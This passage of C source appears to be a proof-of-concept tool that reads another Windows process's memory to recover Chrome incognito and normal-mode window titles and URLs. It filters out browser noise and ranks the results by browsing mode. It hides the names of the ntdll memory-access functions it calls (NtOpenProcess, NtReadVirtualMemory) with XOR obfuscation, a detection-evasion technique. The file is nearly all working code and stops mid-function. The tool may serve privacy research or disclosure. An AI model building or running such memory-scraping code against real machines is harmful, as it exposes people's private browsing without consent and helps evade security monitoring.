/*
 * chrome-incognito-residue: C implementation
 */

#if !defined(_WIN64)
#error "poc_explorer must be compiled as 64-bit (x86_64): 32-bit callers cannot walk 64-bit explorer.exe address space"
#endif

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <tlhelp32.h>
#include <winternl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>
#include <stdint.h>

#define CHUNK (16u * 1024u * 1024u)
#define OVERLAP 4096u
#define MAX_ASCII_TITLE 300u
#define MAX_WIDE_TITLE_BYTES 600u
#define MAX_USER_ADDR 0x7FFFFFFF0000ULL
#define URL_MAX_CHARS 2048u
#define URL_MIN_LEN 12u
#define URL_MIN_COPIES 3u

#define READABLE_MASK (PAGE_READONLY | PAGE_READWRITE | PAGE_WRITECOPY | PAGE_EXECUTE_READ | \
                       PAGE_EXECUTE_READWRITE | PAGE_EXECUTE_WRITECOPY)

#define PROCESS_ACCESS (0x0400u | 0x0010u)
#define MAX_DISK_FILE (200ULL * 1024ULL * 1024ULL)
#define MIN_TITLE_CORE 6u
#define MAX_TITLE_CORE_CHARS 60u
#define XOR_KEY 0x5A

static const char SUFFIX_A[] = " - Google Chrome";
static const wchar_t SUFFIX_W[] = L" - Google Chrome";

static const unsigned char OBF_NT_OPEN_PROCESS[] = {
    0x14, 0x2E, 0x15, 0x2A, 0x3F, 0x34, 0x0A, 0x28, 0x35, 0x39, 0x3F, 0x29, 0x29};

static const unsigned char OBF_NT_QUERY_VIRTUAL_MEMORY[] = {
    0x14, 0x2E, 0x0B, 0x2F, 0x3F, 0x28, 0x23, 0x0C, 0x33, 0x28,
    0x2E, 0x2F, 0x3B, 0x36, 0x17, 0x3F, 0x37, 0x35, 0x28, 0x23};

static const unsigned char OBF_NT_READ_VIRTUAL_MEMORY[] = {
    0x14, 0x2E, 0x08, 0x3F, 0x3B, 0x3E, 0x0C, 0x33, 0x28, 0x2E,
    0x2F, 0x3B, 0x36, 0x17, 0x3F, 0x37, 0x35, 0x28, 0x23};

static const wchar_t *const CHROME_PAGES[] = {
    L"what's new", L"new tab", L"new incognito tab", L"untitled", L"settings",
    L"downloads", L"history", L"extensions", L"bookmarks", L"password manager",
    L"welcome to chrome", L"chrome web store", L"google chrome",
    L"sign in - google accounts", L"privacy guide", L"privacy and security",
    L"delete browsing data", L"clear browsing data", L"third-party cookies",
    L"site settings", L"security", L"autofill and passwords", L"payment methods",
    L"search engine", L"appearance", L"on startup", L"performance", L"system",
    L"reset settings", L"about chrome", L"profiles", L"ai innovations", NULL};

static const char *const URL_NOISE[] = {
    "chrome://", "chrome-extension://", "chrome-search://", "devtools://",
    "ogads-pa.", "/about/products?tab=", "utm_source=chrome", "myactivity.google.com/",
    "chrome.google.com/data", "wallet.google.com/", "policies.google.com/",
    "gemini.google.com/apps", "support.google.com/a/answer/15706919", "ga-chrome-actions",
    "source=chrome.crn", "typography", "monotype.com", "agfamonotype", "scripts.sil.org",
    "unicode.org/copyright", "wiki/mit_license", "fontbureau.com", "itcfonts.com",
    "founder.com.cn", "fonts.google.com", "/blob/main/license", "/blob/master/license",
    "adobe.com/type", "linotype.com", "fontfabric", "ascenderfonts", "bitstream.com",
    "urwpp.de", "update.googleapis.com", "clients1.google", "clients2.google",
    "clients3.google", "clients4.google", "clientservices.googleapis", "safebrowsing",
    "gstatic.com", "www.w3.org", "schemas.microsoft.com", "schemas.openxmlformats",
    "://localhost", "://127.0.0.1", "purl.org", "ns.adobe.com", "schema.org",
    "googleapis.com/", "gvt1.com", "chromium.org", "goo.gl/", "crbug.com",
    "content-autofill", "optimizationguide", "accounts.google.com/", "csp.withgoogle.com",
    "ogs.google.com", "play.google.com/log", "doubleclick.net", "google-analytics.com",
    "googletagmanager", "googlesyndication", "adtrafficquality", "sentry.io", "datadoghq",
    "cloudflareinsights", "/gen_204", "/log_event", "/error/", "browser_reporting",
    "cspreport", "/beacon", "support.google.com/chrome", "chromeenterprise.google",
    "chromestatus.com", "google.com/chrome/", "unisolated.invalid", "dns-tunnel-check",
    "privacy-gateway", "pki.goog", "digicert.com", "verisign.com", "/pkiops/", "/pki/",
    "crl.", "ocsp.", "aka.ms/", "go.microsoft.com/fwlink", "usp=chrome_", "chrome_newtab",
    "/installwebapp", "dl.google.com", "google.com/dl/", "delivery.mp.microsoft.com",
    "edgedl.me.gvt1", "www.bing.com/chrome/", "ecosia.org/newtab", NULL};

static const char *const URL_RESOURCE_EXTS[] = {
    "ico", "png", "jpg", "jpeg", "gif", "svg", "webp", "avif", "css", "js", "mjs",
    "woff", "woff2", "ttf", "otf", "map", "json", "wasm", "webmanifest", "crt", "crl", NULL};

typedef NTSTATUS(NTAPI *NtOpenProcess_t)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES, PCLIENT_ID);

typedef NTSTATUS(NTAPI *NtQueryVirtualMemory_t)(HANDLE, PVOID, int, PVOID, SIZE_T, PSIZE_T);
typedef NTSTATUS(NTAPI *NtReadVirtualMemory_t)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);

typedef struct
{
    NtOpenProcess_t NtOpenProcess;
    NtQueryVirtualMemory_t NtQueryVirtualMemory;
    NtReadVirtualMemory_t NtReadVirtualMemory;
} NativeApi;

static NativeApi g_nt;

static int decode_export(const unsigned char *obf, size_t n, char *out, size_t cap)
{
    if (n + 1 > cap)
        return 0;
    for (size_t i = 0; i < n; i++)
        out[i] = (char)(obf[i] ^ XOR_KEY);
    out[n] = 0;
    return 1;
}

static int load_native_api(char *err, size_t cap)
{
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll)
    {
        snprintf(err, cap, "GetModuleHandleW(ntdll.dll) failed (error %lu)",
                 (unsigned long)GetLastError());
        return 0;
    }
    char name[64];
    decode_export(OBF_NT_OPEN_PROCESS, sizeof(OBF_NT_OPEN_PROCESS), name, sizeof(name));
    g_nt.NtOpenProcess = (NtOpenProcess_t)(void *)GetProcAddress(ntdll, name);
    decode_export(OBF_NT_QUERY_VIRTUAL_MEMORY, sizeof(OBF_NT_QUERY_VIRTUAL_MEMORY), name,
                  sizeof(name));
    g_nt.NtQueryVirtualMemory = (NtQueryVirtualMemory_t)(void *)GetProcAddress(ntdll, name);
    decode_export(OBF_NT_READ_VIRTUAL_MEMORY, sizeof(OBF_NT_READ_VIRTUAL_MEMORY), name,
                  sizeof(name));
    g_nt.NtReadVirtualMemory = (NtReadVirtualMemory_t)(void *)GetProcAddress(ntdll, name);
    if (!g_nt.NtOpenProcess || !g_nt.NtQueryVirtualMemory || !g_nt.NtReadVirtualMemory)
    {
        snprintf(err, cap, "required ntdll exports not found");
        return 0;
    }
    return 1;
}

static void ntstatus_str(NTSTATUS st, char *out, size_t cap)
{
    unsigned long code = (unsigned long)(ULONG)st;
    const char *name = NULL;
    switch (code)
    {
    case 0xC0000022UL:
        name = "STATUS_ACCESS_DENIED";
        break;
    case 0xC000000DUL:
        name = "STATUS_INVALID_PARAMETER";
        break;
    case 0xC0000008UL:
        name = "STATUS_INVALID_HANDLE";
        break;
    case 0xC0000005UL:
        name = "STATUS_ACCESS_VIOLATION";
        break;
    case 0x8000000DUL:
        name = "STATUS_PARTIAL_COPY";
        break;
    default:
        break;
    }
    if (name)
        snprintf(out, cap, "%s (0x%08lX)", name, code);
    else
        snprintf(out, cap, "NTSTATUS 0x%08lX", code);
}

typedef struct
{
    DWORD pid;
    DWORD ppid;
    wchar_t name[260];
} ProcInfo;
typedef struct
{
    ProcInfo *items;
    size_t count, cap;
} ProcList;

enum
{
    CLS_INCOGNITO = 0,
    CLS_NORMAL = 1,
    CLS_UNCLASSIFIED = 2
};
static const char *class_label(int cls)
{
    switch (cls)
    {
    case CLS_INCOGNITO:
        return "incognito";
    case CLS_NORMAL:
        return "normal";
    default:
        return "unclassified";
    }
}
static int class_rank(int cls)
{
    return cls == CLS_INCOGNITO ? 0 : (cls == CLS_UNCLASSIFIED ? 1 : 2);
}

typedef struct
{
    char *title; /* UTF-8, owned */
    int cls;
    unsigned utf16le;
    unsigned ascii;
    uint64_t first_addr;
    DWORD first_protect;
    DWORD first_type;
} TitleEntry;

typedef struct
{
    TitleEntry *items;
    size_t count, cap;
} TitleList;

typedef struct
{
    char *url; /* UTF-8, owned */
    int cls;
    unsigned utf16le;
    unsigned ascii;
    uint64_t first_addr;
    DWORD first_protect;
    DWORD first_type;
} UrlEntry;

typedef struct
{
    UrlEntry *items;
    size_t count, cap;
} UrlList;

typedef struct
{
    char process[260]; /* UTF-8 */
    DWORD pid;
    int ok;
    char error[256];
    uint64_t bytes_read;
    unsigned regions_read;
    uint64_t queries;
    uint64_t reads;
    double elapsed_ms;
    char profile[1024];
    unsigned disk_files;
    uint64_t disk_bytes;
    TitleList titles;
    UrlList urls;
} ProcReport;

typedef struct
{
    DWORD pid;
    char name[260];
    int want_titles;
    int want_urls;
} Target;

static int is_ascii_print(unsigned char b) { return b >= 0x20 && b < 0x7F; }

static int is_content_w(wchar_t c)
{
    return (c >= L'0' && c <= L'9') || (c >= L'A' && c <= L'Z') ||
           (c >= L'a' && c <= L'z') || c >= 0x80;
}

static wchar_t lower_ch(wchar_t c)
{
    return (c >= L'A' && c <= L'Z') ? (wchar_t)(c + 32) : c;
}

static void to_lower_copy(const wchar_t *src, wchar_t *dst, size_t cap)
{
    size_t i = 0;
    for (; src[i] && i + 1 < cap; i++)
        dst[i] = lower_ch(src[i]);
    dst[i] = 0;
}

static char *dup_str(const char *s)
{
    size_t n = strlen(s) + 1;
    char *p = (char *)malloc(n);
    if (p)
        memcpy(p, s, n);
    return p;
}

static int wide_to_utf8(const wchar_t *w, char *out, int cap)
{
    return WideCharToMultiByte(CP_UTF8, 0, w, -1, out, cap, NULL, NULL) > 0;
}

static char *wide_to_utf8_dup(const wchar_t *w)
{
    int n = WideCharToMultiByte(CP_UTF8, 0, w, -1, NULL, 0, NULL, NULL);
    if (n <= 0)
        return NULL;
    char *out = (char *)malloc((size_t)n);
    if (!out)
        return NULL;
    if (WideCharToMultiByte(CP_UTF8, 0, w, -1, out, n, NULL, NULL) <= 0)
    {
        free(out);
        return NULL;
    }
    return out;
}

static wchar_t *utf8_to_wide_dup(const char *s)
{
    int n = MultiByteToWideChar(CP_UTF8, 0, s, -1, NULL, 0);
    if (n <= 0)
        return NULL;
    wchar_t *out = (wchar_t *)malloc((size_t)n * sizeof(wchar_t));
    if (!out)
        return NULL;
    if (MultiByteToWideChar(CP_UTF8, 0, s, -1, out, n) <= 0)
    {
        free(out);
        return NULL;
    }
    return out;
}

static const unsigned char *mem_find(const unsigned char *hay, size_t hlen,
                                     const unsigned char *needle, size_t nlen)
{
    if (nlen == 0 || hlen < nlen)
        return NULL;
    const unsigned char *p = hay;
    const unsigned char *limit = hay + (hlen - nlen) + 1;
    while (p < limit)
    {
        const unsigned char *q = (const unsigned char *)memchr(p, needle[0], (size_t)(limit - p));
        if (!q)
            return NULL;
        if (nlen == 1 || memcmp(q, needle, nlen) == 0)
            return q;
        p = q + 1;
    }
    return NULL;
}

/* Strip " and <digits> more page(s)" (Chrome groups tab titles). Returns new length. */
static size_t strip_more_pages(wchar_t *s, size_t len)
{
    static const wchar_t P1[] = L" more pages";
    static const wchar_t P2[] = L" more page";
    const size_t p1 = (sizeof(P1) / sizeof(wchar_t)) - 1;
    const size_t p2 = (sizeof(P2) / sizeof(wchar_t)) - 1;
    size_t suflen = 0;
    if (len >= p1 && wcscmp(s + len - p1, P1) == 0)
        suflen = p1;
    else if (len >= p2 && wcscmp(s + len - p2, P2) == 0)
        suflen = p2;
    if (suflen)
    {
        size_t body = len - suflen;
        size_t d = body;
        while (d > 0 && s[d - 1] >= L'0' && s[d - 1] <= L'9')
            d--;
        if (d < body && d >= 5 && wcsncmp(s + d - 5, L" and ", 5) == 0)
        {
            len = d - 5;
            while (len > 0 && s[len - 1] == L' ')
                len--;
            s[len] = 0;
        }
    }
    return len;
}

/* Clean and validate a candidate title in place. Returns 1 if kept. */
static int clean_title(wchar_t *buf)
{
    wchar_t *s = buf;
    while (*s == L' ' || *s == L'\t')
        s++;
    size_t len = wcslen(s);
    while (len > 0 && (s[len - 1] == L' ' || s[len - 1] == L'\t'))
        len--;
    s[len] = 0;
    if (len < 2)
        return 0;

    len = strip_more_pages(s, len);

    /* Chrome stores some titles after a stray '@' byte. */
    if (s[0] == L'@' && s[1] != 0 && s[1] != L' ' && s[1] != L'\t')
    {
        s++;
        len--;
    }
    if (len < 2)
        return 0;

    int has_content = 0;
    for (size_t i = 0; i < len; i++)
    {
        if (is_content_w(s[i]))
        {
            has_content = 1;
            break;
        }
    }
    if (!has_content)
        return 0;

    if (len > 511)
        len = 511; /* titles are capped at 300 code units; defensive */
    s[len] = 0;

    wchar_t low[512];
    to_lower_copy(s, low, 512);

    if (wcsncmp(low, L"group |", 7) == 0)
        return 0;
    if (wcsstr(low, L"window split layout") || wcsstr(low, L"window focus layout"))
        return 0;
    /* Windows Snap accessibility labels: "<title>, Bottom right quarter, 50% width..." */
    if (wcsstr(low, L"% width"))
        return 0;
    if (wcsstr(low, L", "))
    {
        int dir = wcsstr(low, L" top") || wcsstr(low, L" bottom") ||
                  wcsstr(low, L" left") || wcsstr(low, L" right");
        int frac = wcsstr(low, L" quarter") || wcsstr(low, L" half") ||
                   wcsstr(low, L" third") || wcsstr(low, L" two-thirds");
        if (dir && frac)
            return 0;
    }
    for (size_t i = 0; CHROME_PAGES[i]; i++)
    {
        size_t plen = wcslen(CHROME_PAGES[i]);
        if (plen >= len && wcscmp(CHROME_PAGES[i] + plen - len, low) == 0)
        {
            if (plen == len || CHROME_PAGES[i][plen - len - 1] != L' ')
                return 0;
        }
    }

    if (s != buf)
        memmove(buf, s, (len + 1) * sizeof(wchar_t));
    return 1;
}

static void record_title(TitleList *list, const wchar_t *wt, int wide,
                         uint64_t addr, DWORD protect, DWORD type)
{
    char *utf8 = wide_to_utf8_dup(wt);
    if (!utf8)
        return;
    for (size_t i = 0; i < list->count; i++)
    {
        if (strcmp(list->items[i].title, utf8) == 0)
        {
            if (wide)
                list->items[i].utf16le++;
            else
                list->items[i].ascii++;
            free(utf8);
            return;
        }
    }
    if (list->count == list->cap)
    {
        size_t ncap = list->cap ? list->cap * 2 : 16;
        TitleEntry *ni = (TitleEntry *)realloc(list->items, ncap * sizeof(TitleEntry));
        if (!ni)
        {
            free(utf8);
            return;
        }
        list->items = ni;
        list->cap = ncap;
    }
    TitleEntry *e = &list->items[list->count++];
    e->title = utf8;
    e->cls = CLS_UNCLASSIFIED;
    e->utf16le = wide ? 1u : 0u;
    e->ascii = wide ? 0u : 1u;
    e->first_addr = addr;
    e->first_protect = protect;
    e->first_type = type;
}

static int title_cmp(const void *a, const void *b)
{
    const TitleEntry *x = (const TitleEntry *)a;
    const TitleEntry *y = (const TitleEntry *)b;
    int rx = class_rank(x->cls), ry = class_rank(y->cls);
    if (rx != ry)
        return rx < ry ? -1 : 1;
    unsigned cx = x->utf16le + x->ascii;
    unsigned cy = y->utf16le + y->ascii;
    if (cx != cy)
        return cx < cy ? 1 : -1;
    return strcmp(x->title, y->title);
}

static int record_url(UrlList *list, const char *url, int wide,
                      uint64_t addr, DWORD protect, DWORD type)
{
    for (size_t i = 0; i < list->count; i++)
    {
        if (strcmp(list->items[i].url, url) == 0)
        {
            if (wide)
                list->items[i].utf16le++;
            else
                list->items[i].ascii++;
            return 1;
        }
    }
    if (list->count == list->cap)
    {
        size_t ncap = list->cap ? list->cap * 2 : 16;
        UrlEntry *ni = (UrlEntry *)realloc(list->items, ncap * sizeof(UrlEntry));
        if (!ni)
            return 0;
        list->items = ni;
        list->cap = ncap;
    }
    UrlEntry *e = &list->items[list->count];
    e->url = dup_str(url);
    if (!e->url)
        return 0;
    e->cls = CLS_UNCLASSIFIED;
    e->utf16le = wide ? 1u : 0u;
    e->ascii = wide ? 0u : 1u;
    e->first_addr = addr;
    e->first_protect = protect;
    e->first_type = type;
    list->count++;
    return 1;
}

static int url_cmp(const void *a, const void *b)
{
    const UrlEntry *x = (const UrlEntry *)a;
    const UrlEntry *y = (const UrlEntry *)b;
    int rx = class_rank(x->cls), ry = class_rank(y->cls);
    if (rx != ry)
        return rx < ry ? -1 : 1;
    unsigned cx = x->utf16le + x->ascii;
    unsigned cy = y->utf16le + y->ascii;
    if (cx != cy)
        return cx < cy ? 1 : -1;
    return strcmp(x->url, y->url);
}

static int is_url_char(unsigned char c)
{
    if (c == 0)
        return 0;
    if ((c >= '0' && c <= '9') || (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z'))
        return 1;
    return strchr("-._~:/?#[]@!$&'()*+,;=%", (int)c) != NULL;
}

static int starts_with(const char *s, const char *prefix)
{
    return strncmp(s, prefix, strlen(prefix)) == 0;
}

static int ends_with(const char *s, const char *suffix)
{
    size_t ls = strlen(s), lf = strlen(suffix);
    return ls >= lf && memcmp(s + ls - lf, suffix, lf) == 0;
}

static int valid_tld(const char *tld)
{
    size_t n = strlen(tld);
    if (n >= 2 && n <= 24)
    {
        int all = 1;
        for (size_t i = 0; i < n; i++)
        {
            if (!(tld[i] >= 'a' && tld[i] <= 'z'))
            {
                all = 0;
                break;
            }
        }
        if (all)
            return 1;
    }
    if (starts_with(tld, "xn--"))
    {
        size_t m = n - 4;
        if (m < 1 || m > 59)
            return 0;
        for (size_t i = 4; i < n; i++)
        {
            char c = tld[i];
            if (!((c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') || c == '-'))
                return 0;
        }
        return 1;
    }
    return 0;
}

static int has_nonempty_q(const char *low)
{
    const char *p = low;
    while ((p = strstr(p, "q=")) != NULL)
    {
        char before = (p == low) ? 0 : p[-1];
        char after = p[2];
        if ((before == '?' || before == '&') && after != 0 && after != '&' && after != '#')
            return 1;
        p += 2;
    }
    return 0;
}

static int has_glued_url(const char *low)
{
    size_t n = strlen(low);
    if (n <= 8)
        return 0;
    const char *tail = low + 8;
    static const char *const pats[2] = {"http://", "https://"};
    for (int s = 0; s < 2; s++)
    {
        const char *p = tail;
        size_t pl = strlen(pats[s]);
        while ((p = strstr(p, pats[s])) != NULL)
        {
            if (p > tail)
            {
                unsigned char prev = (unsigned char)p[-1];
                if ((prev >= 'a' && prev <= 'z') || (prev >= '0' && prev <= '9'))
                    return 1;
            }
            p += pl;
        }
    }
    return 0;
}

static int is_resource_path(const char *plow)
{
    for (size_t i = 0; URL_RESOURCE_EXTS[i]; i++)
    {
        char dot[16];
        snprintf(dot, sizeof(dot), ".%s", URL_RESOURCE_EXTS[i]);
        size_t dl = strlen(dot);
        size_t pl = strlen(plow);
        if (pl >= dl && memcmp(plow + pl - dl, dot, dl) == 0)
            return 1;
        if (pl > dl)
        {
            unsigned char last = (unsigned char)plow[pl - 1];
            int alnum = (last >= '0' && last <= '9') || (last >= 'A' && last <= 'Z') ||
                        (last >= 'a' && last <= 'z');
            if (alnum && memcmp(plow + pl - 1 - dl, dot, dl) == 0)
                return 1;
        }
    }
    return 0;
}

static int clean_url(const char *raw, char *out, size_t outcap)
{
    char u[URL_MAX_CHARS + 1];
    size_t len = strlen(raw);
    if (len > URL_MAX_CHARS)
        len = URL_MAX_CHARS;
    memcpy(u, raw, len);
    u[len] = 0;

    while (len > 0 && strchr(".,;:'\")]}>", u[len - 1]))
        u[--len] = 0;

    size_t start = len > 8 ? 8 : len;
    const char *tail = u + start;
    const char *inner = strstr(tail, "/http://");
    const char *inner2 = strstr(tail, "/https://");
    if (!inner || (inner2 && inner2 < inner))
        inner = inner2;
    if (inner)
    {
        memmove(u, inner + 1, strlen(inner + 1) + 1);
        len = strlen(u);
    }

    char low[URL_MAX_CHARS + 1];
    for (size_t i = 0; i <= len; i++)
        low[i] = (u[i] >= 'A' && u[i] <= 'Z') ? (char)(u[i] + 32) : u[i];

    if (len < URL_MIN_LEN)
        return 0;
    for (size_t i = 0; URL_NOISE[i]; i++)
    {
        if (strstr(low, URL_NOISE[i]))
            return 0;
    }
    if (starts_with(low, "https://support.google.com/") && strstr(low, "?p="))
        return 0;
    if (starts_with(low, "https://www.google.") && strstr(low, "/search?") && !has_nonempty_q(low))
        return 0;
    if (has_glued_url(low))
        return 0;
    if (strstr(u, "%s") || strchr(u, '*') || ends_with(low, "_default"))
        return 0;
    {
        const char *slash = strrchr(low, '/');
        if (slash && strstr(slash, "_default"))
            return 0;
    }

    const char *scheme = strstr(u, "://");
    if (!scheme)
        return 0;
    const char *rest = scheme + 3;
    size_t host_port_len = strcspn(rest, "/?#");
    if (host_port_len >= 512)
        return 0;
    char host_port[512];
    memcpy(host_port, rest, host_port_len);
    host_port[host_port_len] = 0;
    const char *at = strrchr(host_port, '@');
    const char *hp = at ? at + 1 : host_port;
    const char *colon = strrchr(hp, ':');
    char host[512];
    if (colon)
    {
        if (colon[1] == 0)
            return 0;
        for (const char *p = colon + 1; *p; p++)
        {
            if (!(*p >= '0' && *p <= '9'))
                return 0;
        }
        size_t hl = (size_t)(colon - hp);
        if (hl >= sizeof(host))
            return 0;
        memcpy(host, hp, hl);
        host[hl] = 0;
    }
    else
    {
        if (strlen(hp) >= sizeof(host))
            return 0;
        strcpy(host, hp);
    }

    int labels = 0, ok = host[0] != 0;
    const char *last_label = host;
    const char *p = host;
    while (ok)
    {
        const char *dot = strchr(p, '.');
        size_t ll = dot ? (size_t)(dot - p) : strlen(p);
        if (ll == 0)
        {
            ok = 0;
            break;
        }
        for (size_t i = 0; i < ll; i++)
        {
            if (p[i] >= 'A' && p[i] <= 'Z')
            {
                ok = 0;
                break;
            }
        }
        if (!ok)
            break;
        labels++;
        last_label = p;
        if (!dot)
            break;
        p = dot + 1;
    }
    if (!ok || labels < 2 || !valid_tld(last_label))
        return 0;

    const char *path = rest + host_port_len;
    if (path[0] == 0)
        return 0;
    size_t path_only_len = strcspn(path, "?#");
    if (path_only_len == 2)
        return 0;
    char path_low[URL_MAX_CHARS + 1];
    size_t pl = path_only_len > URL_MAX_CHARS ? URL_MAX_CHARS : path_only_len;
    for (size_t i = 0; i < pl; i++)
    {
        char c = path[i];
        path_low[i] = (c >= 'A' && c <= 'Z') ? (char)(c + 32) : c;
    }
    path_low[pl] = 0;
    if (is_resource_path(path_low))
        return 0;

    if (len + 1 > outcap)
        return 0;
    memcpy(out, u, len + 1);
    return 1;
}

static void scan_urls_window(const unsigned char *win, size_t wlen, uint64_t win_abs, size_t carry,
                             DWORD protect, DWORD type, UrlList *urls)
{
    static const char *const schemes[2] = {"http://", "https://"};
    for (int s = 0; s < 2; s++)
    {
        size_t nlen = strlen(schemes[s]);
        size_t i = 0;
        while (i + nlen <= wlen)
        {
            const unsigned char *p =
                mem_find(win + i, wlen - i, (const unsigned char *)schemes[s], nlen);
            if (!p)
                break;
            size_t at = (size_t)(p - win);
            size_t end = at + nlen;
            while (end < wlen && end - at < URL_MAX_CHARS && is_url_char(win[end]))
                end++;
            size_t len = end - at;
            if (end > carry && end < wlen && len >= URL_MIN_LEN)
            {
                char raw[URL_MAX_CHARS + 1];
                memcpy(raw, win + at, len);
                raw[len] = 0;
                char cleaned[URL_MAX_CHARS + 1];
                if (clean_url(raw, cleaned, sizeof(cleaned)))
                    record_url(urls, cleaned, 0, win_abs + at, protect, type);
            }
            i = at + 1;
        }
    }

    static const wchar_t *const wschemes[2] = {L"http://", L"https://"};
    for (int s = 0; s < 2; s++)
    {
        const unsigned char *needle = (const unsigned char *)wschemes[s];
        size_t nlen = wcslen(wschemes[s]) * sizeof(wchar_t);
        size_t i = 0;
        while (i + nlen <= wlen)
        {
            const unsigned char *p = mem_find(win + i, wlen - i, needle, nlen);
            if (!p)
                break;
            size_t at = (size_t)(p - win);
            if (((win_abs + at) & 1u) != 0)
            {
                i = at + 1;
                continue;
            }
            size_t pos = at + nlen;
            size_t chars = 0;
            while (pos + 1 < wlen && chars < URL_MAX_CHARS)
            {
                unsigned char lo = win[pos];
                unsigned char hi = win[pos + 1];
                if (hi != 0 || !is_url_char(lo))
                    break;
                pos += 2;
                chars++;
            }
            size_t total_chars = nlen / sizeof(wchar_t) + chars;
            if (pos > carry && pos < wlen && total_chars >= URL_MIN_LEN)
            {
                char raw[URL_MAX_CHARS + 1];
                size_t k = 0;
                for (size_t q = at; q < pos && k < URL_MAX_CHARS; q += 2)
                    raw[k++] = (char)win[q];
                raw[k] = 0;
                char cleaned[URL_MAX_CHARS + 1];
                if (clean_url(raw, cleaned, sizeof(cleaned)))
                    record_url(urls, cleaned, 1, win_abs + at, protect, type);
            }
            i = at + 1;
        }
    }
}

static void scan_window(const unsigned char *win, size_t wlen, uint64_t win_abs, size_t carry,
                        DWORD protect, DWORD type, int want_titles, int want_urls,
                        TitleList *titles, UrlList *urls)
{
    if (want_titles)
    {
        const size_t alen = sizeof(SUFFIX_A) - 1;
        size_t i = 0;
        while (i + alen <= wlen)
        {
            const unsigned char *p =
                mem_find(win + i, wlen - i, (const unsigned char *)SUFFIX_A, alen);
            if (!p)
                break;
            size_t at = (size_t)(p - win);
            size_t end = at + alen;
            if (end > carry && (end == wlen || !is_ascii_print(win[end])))
            {
                size_t j = at;
                while (j > 0 && (at - j) < MAX_ASCII_TITLE && is_ascii_print(win[j - 1]))
                    j--;
                size_t n = at - j;
                if (n > 0 && n < 512)
                {
                    wchar_t tmp[512];
                    for (size_t k = 0; k < n; k++)
                        tmp[k] = (wchar_t)win[j + k];
                    tmp[n] = 0;
                    if (clean_title(tmp))
                        record_title(titles, tmp, 0, win_abs + j, protect, type);
                }
            }
            i = at + 1;
        }

        const unsigned char *sw = (const unsigned char *)SUFFIX_W;
        const size_t swlen = sizeof(SUFFIX_W) - sizeof(wchar_t); /* bytes, excludes NUL */
        i = 0;
        while (i + swlen <= wlen)
        {
            const unsigned char *p = mem_find(win + i, wlen - i, sw, swlen);
            if (!p)
                break;

            size_t at = (size_t)(p - win);
            size_t end = at + swlen;

            if (end > carry && ((win_abs + at) & 1u) == 0)
            {
                size_t j = at;
                while (j >= 2 && (at - j) < MAX_WIDE_TITLE_BYTES)
                {
                    wchar_t cu = (wchar_t)(win[j - 2] | ((wchar_t)win[j - 1] << 8));
                    if (cu < 0x20 || cu >= 0x7F)
                        break;
                    j -= 2;
                }
                size_t n = (at - j) / 2;
                if (n > 0 && n < 512)
                {
                    wchar_t tmp[512];
                    for (size_t k = 0; k < n; k++)
                        tmp[k] = (wchar_t)(win[j + 2 * k] | ((wchar_t)win[j + 2 * k + 1] << 8));
                    tmp[n] = 0;
                    if (clean_title(tmp))
                        record_title(titles, tmp, 1, win_abs + j, protect, type);
                }
            }
            i = at + 1;
        }
    }

    if (want_urls)
        scan_urls_window(win, wlen, win_abs, carry, protect, type, urls);
}

static void scan_region(HANDLE h, uint64_t base, size_t size, DWORD protect, DWORD type,
                        unsigned char *buf, int want_titles, int want_urls,
                        TitleList *titles, UrlList *urls, ProcReport *rep)
{
    size_t off = 0;
    size_t carry = 0;
    unsigned chunks_ok = 0;

    while (off < size)
    {
        size_t n = size - off;
        if (n > CHUNK)
            n = CHUNK;
        SIZE_T got = 0;
        /* STATUS_PARTIAL_COPY (0x8000000D) can still return bytes; trust `got`. */
        NTSTATUS st =
            g_nt.NtReadVirtualMemory(h, (PVOID)(uintptr_t)(base + off), buf + carry, n, &got);
        (void)st;
        rep->reads++;
        if (got == 0)
        {
            carry = 0;
            off += n;
            continue;
        }
        chunks_ok++;
        rep->bytes_read += (uint64_t)got;

        size_t wlen = carry + (size_t)got;
        uint64_t wabs = base + off - carry;
        scan_window(buf, wlen, wabs, carry, protect, type, want_titles, want_urls, titles, urls);

        size_t nc = wlen < OVERLAP ? wlen : OVERLAP;
        memmove(buf, buf + (wlen - nc), nc);
        carry = nc;
        off += n;
    }
    if (chunks_ok > 0)
        rep->regions_read++;
}

static int scan_pid(DWORD pid, const char *process, int all_regions, int want_titles,
                    int want_urls, ProcReport *rep)
{
    ULONGLONG t0 = GetTickCount64();
    memset(rep, 0, sizeof(*rep));
    rep->pid = pid;
    snprintf(rep->process, sizeof(rep->process), "%s", process);

    OBJECT_ATTRIBUTES oa;
    InitializeObjectAttributes(&oa, NULL, 0, NULL, NULL);
    CLIENT_ID cid;
    cid.UniqueProcess = (HANDLE)(ULONG_PTR)pid;
    cid.UniqueThread = NULL;
    HANDLE h = NULL;
    NTSTATUS st = g_nt.NtOpenProcess(&h, PROCESS_ACCESS, &oa, &cid);

    if (st < 0)
    {
        rep->ok = 0;
        ntstatus_str(st, rep->error, sizeof(rep->error));
        rep->elapsed_ms = (double)(GetTickCount64() - t0);
        return 0;
    }
    rep->ok = 1;

    unsigned char *buf = (unsigned char *)malloc(CHUNK + OVERLAP);
    if (!buf)
    {
        rep->ok = 0;
        snprintf(rep->error, sizeof(rep->error), "out of memory");
        CloseHandle(h);
        rep->elapsed_ms = (double)(GetTickCount64() - t0);
        return 0;
    }

    uint64_t addr = 0;
    MEMORY_BASIC_INFORMATION mbi;
    while (addr < MAX_USER_ADDR)
    {
        SIZE_T ret_len = 0;
        /* MemoryInformationClass 0 = MemoryBasicInformation (phnt ntmmapi.h). */
        st = g_nt.NtQueryVirtualMemory(h, (PVOID)(uintptr_t)addr, 0, &mbi, sizeof(mbi), &ret_len);
        rep->queries++;
        if (st < 0)
            break;
        uint64_t base = (uint64_t)(uintptr_t)mbi.BaseAddress;
        size_t size = (size_t)mbi.RegionSize;
        if (size == 0)
            break;
        DWORD p = mbi.Protect;
        int broad = all_regions || want_urls;
        int selected;
        if (broad)
        {
            selected = mbi.State == MEM_COMMIT && mbi.Type != MEM_IMAGE &&
                       (p & READABLE_MASK) != 0 &&
                       (p & (PAGE_GUARD | PAGE_NOACCESS)) == 0;
        }
        else
        {
            /* Quiet default: only private read/write heap pages (modifier bits ignored). */
